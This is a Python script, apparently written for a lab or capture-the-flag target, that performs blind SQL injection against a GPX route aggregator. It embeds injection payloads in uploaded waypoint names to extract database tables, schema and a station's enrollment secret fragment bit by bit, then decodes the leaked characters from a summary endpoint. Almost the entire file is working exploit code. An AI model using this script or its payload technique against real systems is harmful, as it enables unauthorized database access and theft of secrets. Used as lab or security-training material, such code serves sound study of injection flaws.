"""Small blind SQLi probe for Peak 404 Camp Blue's GPX aggregator."""
import argparse
import json
import requests
import time
import xml.sax.saxutils as xml

BASE = None
QUERIES = {
    'tables': "SELECT group_concat(name, ',') FROM sqlite_master WHERE type='table'",
    'schema': "SELECT group_concat(sql, ';') FROM sqlite_master WHERE type='table'",
    'stations_schema': "SELECT sql FROM sqlite_master WHERE name='stations'",
    'stations_columns': "SELECT group_concat(name, ',') FROM pragma_table_info('stations')",
    'station_secret': "SELECT enroll_secret_fragment FROM stations WHERE station_serial=4291",
    'station_serial': "SELECT CAST(station_serial AS TEXT) FROM stations LIMIT 1",
}

def get_session():
    return requests.Session()

def retry(method, url, **kwargs):
    for attempt in range(5):
        try:
            return method(url, timeout=6, **kwargs)
        except requests.RequestException as e:
            print('network retry', attempt + 1, str(e)[-120:], flush=True)
            time.sleep(2)
    raise RuntimeError('network unavailable')

def make_name(prefix, query, pos, bit):
    return f"{prefix}p{pos:02d}b{bit:03d}' OR ((unicode(substr(({query}),{pos},1)) & {bit}) != 0) -- "

def upload(query, offset, length):
    if length * 8 > 128:
        raise ValueError('maximum 16 characters per route')
    prefix = 'sq7b' + str(int(time.time())) + 'z'
    names = [make_name(prefix, query, pos, bit)
             for pos in range(offset, offset + length)
             for bit in (1, 2, 4, 8, 16, 32, 64, 128)]
    gpx = '<gpx version="1.1">' + ''.join(
        '<wpt lat="0" lon="0"><name>' + xml.escape(n) + '</name></wpt>'
        for n in names) + '</gpx>'
    s = get_session()
    r = retry(s.post, BASE + '/routes/upload?route=' + prefix,
              data=gpx, headers={'Content-Type': 'application/xml'})
    print('upload', r.status_code, r.text, flush=True)
    print('prefix', prefix, 'positions', offset, offset + length - 1, flush=True)

def decode(prefix):
    s = get_session()
    r = retry(s.get, BASE + '/summary')
    data = r.json()
    print('last_run_utc', data.get('last_run_utc'), flush=True)
    parsed = {}
    for item in data.get('waypoints', []):
        name = item['name']
        if not name.startswith(prefix + 'p'):
            continue
        stem = name.split("' OR", 1)[0]
        p, b = stem[len(prefix)+1:].split('b')
        parsed[(int(p), int(b))] = item['status']
    print('probes', len(parsed), flush=True)
    chars = []
    for pos in sorted({p for p, _ in parsed}):
        value = 0
        bad = False
        for bit in (1, 2, 4, 8, 16, 32, 64, 128):
            status = parsed.get((pos, bit))
            if status == 'indexed':
                value |= bit
            elif status == 'no match':
                pass
            else:
                bad = True
        chars.append((pos, value, chr(value) if value else '', bad))
    for pos, value, char, bad in chars:
        print(pos, value, repr(char), 'BAD' if bad else '', flush=True)
    print('TEXT', ''.join(c for _, _, c, _ in chars), flush=True)

if __name__ == '__main__':
    p = argparse.ArgumentParser()
    p.add_argument('--base', required=True,
                   help='URL do Camp Blue, por exemplo http://IP_DA_LAB_MACHINE:9200')
    p.add_argument('mode', choices=['upload', 'decode'])
    p.add_argument('arg')
    p.add_argument('offset', type=int, nargs='?', default=1)
    p.add_argument('length', type=int, nargs='?', default=16)
    a = p.parse_args()
    BASE = a.base.rstrip('/')
    if a.mode == 'upload':
        upload(QUERIES.get(a.arg, a.arg), a.offset, a.length)
    else:
        decode(a.arg)
